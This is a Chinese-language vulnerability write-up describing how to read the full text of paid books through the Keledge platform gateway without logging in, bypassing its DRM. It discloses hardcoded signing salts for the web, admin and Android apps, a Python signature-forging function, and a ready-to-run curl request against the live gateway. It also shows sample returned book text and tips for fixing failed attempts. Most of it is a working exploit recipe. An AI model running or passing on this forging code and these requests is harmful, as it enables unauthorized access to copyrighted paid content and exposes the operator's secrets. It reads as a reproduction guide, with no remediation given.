# 可知平台网关 /Content/FullTextSearch 未授权全文读取任意图书正文（DRM 绕过）

## 前置条件
- 无需任何账号 / 登录态 / AccessToken / DeviceToken
- 签名算法与盐值复用知识库条目 id=508：
  - 盐 `OI2W_YeeUw%OHutldsad1xae1`（来自公开前端 token.js compatibleGetToken）
  - `Token = SHA1( 按 key 的小写排序后 "k=v" 无分隔符直拼 + 盐 )`，AppId 固定 7
- 网关入口：`https://gateway.keledge.com/transfer`

## 签名脚本（照抄 id=508 的 forge）
```python
import hashlib
SALT = 'OI2W_YeeUw%OHutldsad1xae1'
def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()
```

## 复现请求（GET，参数全放 query）
```bash
curl -sk 'https://gateway.keledge.com/transfer/Content/FullTextSearch?keyword=%E8%AF%AD%E8%A8%80%E6%A8%A1%E5%9E%8B&skuExternalId=P00003-01-66897-Pdf&cp=1&ps=20&ApiName=/Content/FullTextSearch&AppId=7&AccessToken=&DeviceToken=&BridgePlatformName=kezhi_web&timestamp=2026-11-11 08:15:47&apiversion=1.0&appversion=1.9.0&random=0.00349&nonce=<uuid>&Token=<sha1>' -A "Mozilla/5.0"
```

## 响应（命中判据）
```json
HTTP/1.1 200
{"Success":true,"Code":200,"Description":"成功","Data":{"RecordCount":922,"ItemList":[
  {"Value":"本书内容包括绪论、语言单元获取、词的表示、N-gram语言模型、神经网络语言模型、预训练语言模型、大语言模型、大语言模型评测、大语言模型上下文长度拓展、大语言模型知识增强、大语言模型智能体、融合视觉信息的自然语言处理等。","Url":"f690229642a2b8bc66e9fbb05793266b","KeyWord":"语言模型"},
  {"Value":"CONTENTS目录第 1 章绪　论 1.1 什么是自然语言处理 ……………002 1.2 自然语言处理的知识体系 ………004 ...","Url":"eec43027a0cb57c11a5c812f817e5fb0","KeyWord":"语言模型"},
  ... 分页 cp=1..5 各返回 20 项，正文最长 1356 字符/段
]}}
```

## 跨书验证（接口通用，非单本特例）
```bash
# /Content/FullTextSearch?keyword=软件&skuExternalId=P00011-01-978-7-5678-1703-6_1_1-Epub&cp=1&ps=3
# → RecordCount=63，Value="据了解，有的受蛊惑利用网络修图软件伪造证明…"（另一本书正文原文）
```

## 对照组（证伪条件）
- 签名错误（用了 APP 盐而非网关盐）→ `Code:11`（api接口签名错误）
- 无签名参数 / AppId<=0 → `Code:14`（AppId不能小于等于0）

## 失败常见原因
1. 盐用错：网关(kezhi_web) 用 `OI2W_YeeUw%OHutldsad1xae1`；admin 后台(kezhi_admin, AppId=6) 用 `23LKIUHyjn&*(tfs`；android(AppId=1) 用 `#_E7fyXru12311dddssaa`。
2. 拼接 k=v 时用了 `&` 分隔（必须无分隔符直拼）。
3. 排序没按 `key.lower()`（大小写敏感 sort 会错）。
4. AppId 不是 7（FullTextSearch 走 kezhi_web 前台网关）。
5. skuExternalId 或 keyword 不存在 → RecordCount=0 / ItemList 为空。

## 判定要点
- 无任何登录态、仅签名即可读取正文段落 → 访问控制缺失（未授权直读）。
- 换 skuExternalId 仍返回其它图书正文 → 接口通用，可遍历全库任意图书。
- 直接绕过付费内容 DRM：Value 字段即正文原文，无需购买/阅读授权 URL。